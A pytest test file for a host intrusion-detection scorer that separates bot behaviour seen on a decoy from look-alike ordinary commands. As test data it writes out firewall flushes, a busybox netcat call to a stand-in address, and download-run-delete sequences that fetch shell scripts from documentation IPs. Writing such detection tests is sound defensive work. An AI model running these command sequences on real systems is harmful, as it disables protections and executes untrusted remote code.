"""What real bots did on a decoy and no rule noticed, with the ordinary commands that
look most like it."""

import os
import sys

import pytest

sys.path.insert(0, os.path.dirname(__file__))

from chain_helpers import Host
from chains import ChainEngine
from chains.signals import tag_event
from node_scoring import score_event


def verdict(*argv, **event):
    event = {"comm": argv[0].rsplit("/", 1)[-1][:15], "args": list(argv), **event}
    return score_event(event)


# --- the firewall ----------------------------------------------------------------


@pytest.mark.parametrize(
    "command",
    [
        "iptables -F",
        "/usr/sbin/iptables --flush",
        "iptables -w -F",
        "iptables -w 5 -F",
        "iptables -t filter -F",
        "ip6tables -F",
        "iptables-legacy -F",
        "nft flush ruleset",
        "nft flush ruleset inet",
        "busybox iptables -F",
    ],
)
def test_a_firewall_taken_down(command):
    found = verdict(*command.split())
    assert found["is_threat"] and "firewall" in found["summary"]


@pytest.mark.parametrize(
    "command",
    [
        "iptables -F DOCKER-USER",
        "iptables -t nat -F",
        "iptables --table=nat --flush",
        "iptables -t mangle -F PREROUTING",
        "iptables --wait -t nat -I OUTPUT -j DOCKER_OUTPUT",
        "iptables -A INPUT -m comment --comment -F -j ACCEPT",
        "nft flush table inet sentinel",
        "nft flush chain inet filter input",
        "nft list ruleset",
        "nft -f /etc/nftables.conf",
    ],
)
def test_ordinary_firewall_work(command):
    assert not verdict(*command.split())["is_threat"]


# --- programs that hide ------------------------------------------------------------


@pytest.mark.parametrize(
    "exe",
    [
        "/home/.d",
        "/root/.rrfxd",
        "/usr/.b",
        "/dev/.x/bot",
        "/etc/.cache/run",
        "/root/.8347768736102555498/sshd",
        "/home/ann/.../ssh",
        "/home/ann/. /x",
    ],
)
def test_a_program_in_a_hidden_place(exe):
    found = verdict(exe, exe=exe)
    assert found["is_threat"] and "hidden" in found["summary"]


@pytest.mark.parametrize("exe", ["/root/sshd", "/srv/www/upload/crond", "/mnt/auditd"])
def test_a_program_that_borrows_the_name_of_a_service(exe):
    found = verdict(exe, exe=exe)
    assert found["is_threat"] and "system service" in found["summary"]


def test_the_name_it_was_started_by_counts_too():
    # The sensor may only have seen the program that this one became.
    late = {"exe": "/usr/bin/sleep", "cwd": "/home"}
    assert verdict("./.d", launched="./.d", **late)["is_threat"]
    assert not verdict("sleep", launched="/usr/bin/sleep", **late)["is_threat"]


def test_a_hidden_script_in_a_home_directory_is_ordinary():
    script = {"exe": "/usr/bin/dash", "comm": ".xsession", "cwd": "/home/ann"}
    argv = ("/bin/sh", "/home/ann/.xsession")
    assert not verdict(*argv, launched="/home/ann/.xsession", **script)["is_threat"]


def test_a_hidden_script_in_a_system_directory():
    dash = {"exe": "/usr/bin/dash"}
    assert verdict("/bin/sh", "/mnt/.run.sh", comm=".run.sh", **dash)["is_threat"]
    assert verdict("sh", "/usr/.b", **dash)["is_threat"]
    assert verdict("sh", ".b", cwd="/home", **dash)["is_threat"]


@pytest.mark.parametrize(
    "exe",
    [
        "/home/ann/.local/bin/uv",
        "/home/ann/.cargo/bin/cargo",
        "/home/ann/.vscode-server/bin/0123456789abcdef/node",
        "/root/.nvm/versions/node/v22.1.0/bin/node",
        "/home/ann/app/.venv/bin/python3",
        "/srv/repo/.git/hooks/pre-commit",
        "/var/lib/jenkins/.sdkman/candidates/java/21/bin/java",
        "/opt/app/.runtime/bin/run",
        "/home/ann/.cache/pre-commit/repo1a2b/bin/ruff",
        "/nix/store/abc-git/bin/.git-wrapped",
        "/usr/lib/node_modules/x/node_modules/.bin/tsc",
        "/usr/local/lib/node_modules/.pnpm/x/esbuild",
        "/usr/sbin/sshd",
        "/usr/lib/systemd/systemd",
        "/snap/core/1/usr/sbin/cron",
        "/opt/openssh/sbin/sshd",
        "/init",
    ],
)
def test_ordinary_programs_in_places_with_a_dot(exe):
    assert not verdict(exe, exe=exe)["is_threat"]


@pytest.mark.parametrize(
    "command",
    ["bash /home/ann/.bashrc", "sh .husky/pre-commit", "python3 .ci/build.py"],
)
def test_ordinary_scripts_with_a_dot(command):
    argv = command.split()
    assert not verdict(*argv, exe=f"/usr/bin/{argv[0]}", cwd="/home/ann")["is_threat"]


# --- busybox ---------------------------------------------------------------------


def test_what_busybox_is_asked_to_be_is_what_counts():
    assert verdict("/bin/busybox", "chmod", "777", "/tmp/x")["is_threat"]
    assert verdict("busybox", "nc", "192.0.2.1", "4444")["is_threat"]
    assert not verdict("busybox", "ls", "/tmp")["is_threat"]
    assert not verdict("busybox")["is_threat"]
    assert not verdict("busybox", "--list")["is_threat"]
    event = {"comm": "busybox", "args": "busybox wget http://192.0.2.9/x".split()}
    assert [s.technique for s in tag_event(event)] == ["T1105"]


def test_a_chain_shows_busybox_as_it_was_run():
    host = Host(ChainEngine())
    host.run(100, 50, "bash")
    host.run(101, 100, "busybox chmod 777 /tmp/x")
    (chain,) = host.engine.chains()
    commands = [c["argv"] for n in chain.graph["nodes"] for c in n["commands"]]
    assert ["busybox", "chmod", "777", "/tmp/x"] in commands


# --- received, run, deleted --------------------------------------------------------


def drop(host, path, *, remove=None, shell="bash"):
    """Every command over SSH is a tree of its own, as the server starts them."""
    exe = path.replace("/bin/", "/usr/bin/", 1) if path.startswith("/bin/") else path
    host.run(10, 1, "/usr/sbin/sshd -D", uid=0, ses=None)
    host.run(20, 10, f"scp -t {path}", uid=0)
    host.run(30, 10, [path], uid=0, exe=exe)
    host.run(40, 10, ["rm", "-f", remove or path], uid=0)


def test_received_run_and_deleted_is_a_chain():
    host = Host(ChainEngine())
    drop(host, "/bin/uod53qs2")
    assert not any(score_event(e)["is_threat"] for _, e in host.events)
    (chain,) = host.engine.chains()
    assert chain.origin == "emergent"
    names = {s.signal.name for s in chain.steps}
    assert "Program deleted after it ran" in names


def test_deleting_another_file_or_only_running_it_is_not():
    host = Host(ChainEngine())
    drop(host, "/usr/local/bin/tool", remove="/usr/local/bin/other")
    assert host.engine.chains() == []


def test_a_deploy_script_that_is_copied_run_and_removed_stays_quiet():
    host = Host(ChainEngine())
    drop(host, "/home/dev/deploy.sh")
    assert host.engine.chains() == []


def over_sftp(login_of_the_rest, commands):
    host = Host(ChainEngine())
    host.run(10, 1, "/usr/sbin/sshd -D", uid=0, ses=None)
    host.run(20, 10, "/usr/lib/openssh/sftp-server", uid=0, ses=5)
    for i, command in enumerate(commands):
        host.run(30 + i, 10, command, uid=0, ses=login_of_the_rest)
    return host.engine.chains()


def test_files_copied_over_sftp_count_in_the_same_login_only():
    dropped = ["/usr/bin/uod53qs2", "rm -f /bin/uod53qs2"]
    (chain,) = over_sftp(5, dropped)
    assert chain.origin == "emergent" and len(chain.tactics) == 3
    assert over_sftp(6, dropped) == []


def test_ordinary_work_after_sftp_stays_quiet():
    work = ["/usr/bin/ls /srv", "/usr/bin/tar xf /srv/a.tar", "rm -f /srv/a.tar"]
    assert over_sftp(5, work) == []


def test_a_package_may_remove_what_it_ran():
    host = Host(ChainEngine())
    host.run(100, 50, "/usr/bin/dpkg -i x.deb", uid=0)
    host.run(101, 100, "/usr/bin/helper", uid=0)
    host.run(102, 100, "rm -f /usr/bin/helper", uid=0)
    assert not host.engine.graph.suspects


def test_remembered_programs_are_bounded(monkeypatch):
    monkeypatch.setattr("chains.graph._MAX_WRITERS", 50)
    host = Host(ChainEngine())
    for i in range(200):
        host.run(1000 + i, 50, [f"/usr/bin/p{i}"])
    assert len(host.engine.graph._ran) <= 50


# --- downloaded from a bare address, run and deleted ---------------------------------


def fetch(host, *commands, cwd="/home/dev"):
    host.run(100, 50, "bash")
    for i, command in enumerate(commands):
        host.run(101 + i, 100, command, cwd=cwd)
    return host.engine.chains()


@pytest.mark.parametrize(
    "download",
    [
        "wget -q -O x.sh http://198.51.100.7:9087/p/x.sh",
        "wget http://198.51.100.7/x.sh",
        "wget 198.51.100.7/x.sh",
        "curl -s -o x.sh http://198.51.100.7/x.sh",
        "curl -O http://user:pw@198.51.100.7/x.sh",
        "curl -o x.sh http://[2001:db8::7]/x.sh",
        "busybox wget http://198.51.100.7/x.sh -O x.sh",
        "tftp -g -l x.sh -r sh 198.51.100.7",
        "busybox tftp -g -r x.sh 198.51.100.7",
        "ftpget 198.51.100.7 x.sh remote.sh",
    ],
)
@pytest.mark.parametrize("run", ["sh x.sh", "./x.sh"])
def test_fetched_from_a_bare_address_run_and_deleted(download, run):
    host = Host(ChainEngine())
    extra = {} if run.startswith("sh") else {"exe": "/home/dev/x.sh"}
    host.run(100, 50, "bash")
    host.run(101, 100, download)
    host.run(102, 100, run, **extra)
    host.run(103, 100, "rm -f x.sh")
    assert not any(score_event(e)["is_threat"] for _, e in host.events)
    (chain,) = host.engine.chains()
    names = [s.signal.name for s in chain.steps]
    assert names == [
        "Download from a bare address",
        "Ran a file from a bare address",
        "Program deleted after it ran",
    ]


@pytest.mark.parametrize(
    "commands",
    [
        # How much software is installed, Docker's own script among it.
        [
            "uname -m",
            "id -un",
            "curl -fsSL https://get.example.com -o install.sh",
            "sh install.sh",
            "rm install.sh",
        ],
        ["curl -o x.sh http://10.0.0.5/x.sh", "sh x.sh", "rm x.sh"],
        ["wget http://192.168.1.10:8000/x.sh", "sh x.sh", "rm x.sh"],
        ["curl -o x.sh http://localhost:8000/x.sh", "sh x.sh", "rm x.sh"],
        ["wget https://example.com/v1.2.3.4/x.sh", "sh x.sh", "rm x.sh"],
        ["curl -o r.json http://198.51.100.7/r.json", "cat r.json", "rm r.json"],
        ["curl -o x.sh http://198.51.100.7/x.sh", "sh x.sh"],
        ["curl http://198.51.100.7/health", "sh x.sh", "rm x.sh"],
    ],
)
def test_ordinary_downloads(commands):
    assert fetch(Host(ChainEngine()), *commands) == []


# --- what updates of the system do -----------------------------------------------------

MKINITRAMFS = "chmod 755 /var/tmp/mkinitramfs_CM9FZZ"
RSYSLOG = "/usr/bin/perl /usr/sbin/adduser syslog adm"


def updating(command, exe, **event):
    argv = command.split()
    comm = "adduser" if "adduser" in command else "chmod"
    event = {"uid": 0, "comm": comm, "exe": exe, "cwd": "/", **event}
    return verdict(*argv, **event)["is_threat"]


def test_system_updates_are_ordinary():
    assert not updating(MKINITRAMFS, "/usr/bin/chmod")
    assert not updating(RSYSLOG, "/usr/bin/perl")


@pytest.mark.parametrize(
    "command, exe, event",
    [
        (MKINITRAMFS, "/usr/bin/chmod", {"uid": 1000}),
        (MKINITRAMFS, "/home/ann/chmod", {}),
        (MKINITRAMFS, "/usr/bin/chmod", {"args_partial": True}),
        (MKINITRAMFS + "/x", "/usr/bin/chmod", {}),
        (MKINITRAMFS + " /tmp/x", "/usr/bin/chmod", {}),
        (MKINITRAMFS.replace("755", "4755"), "/usr/bin/chmod", {}),
        (RSYSLOG.replace("syslog", "ann"), "/usr/bin/perl", {}),
        (RSYSLOG.replace("adm", "sudo"), "/usr/bin/perl", {}),
        (RSYSLOG, "/tmp/perl", {}),
    ],
)
def test_what_only_looks_like_an_update_is_reported(command, exe, event):
    assert updating(command, exe, **event)


def test_running_from_the_directory_of_mkinitramfs_is_still_reported():
    exe = "/var/tmp/mkinitramfs_CM9FZZ/x"
    assert verdict(exe, exe=exe, uid=0)["is_threat"]
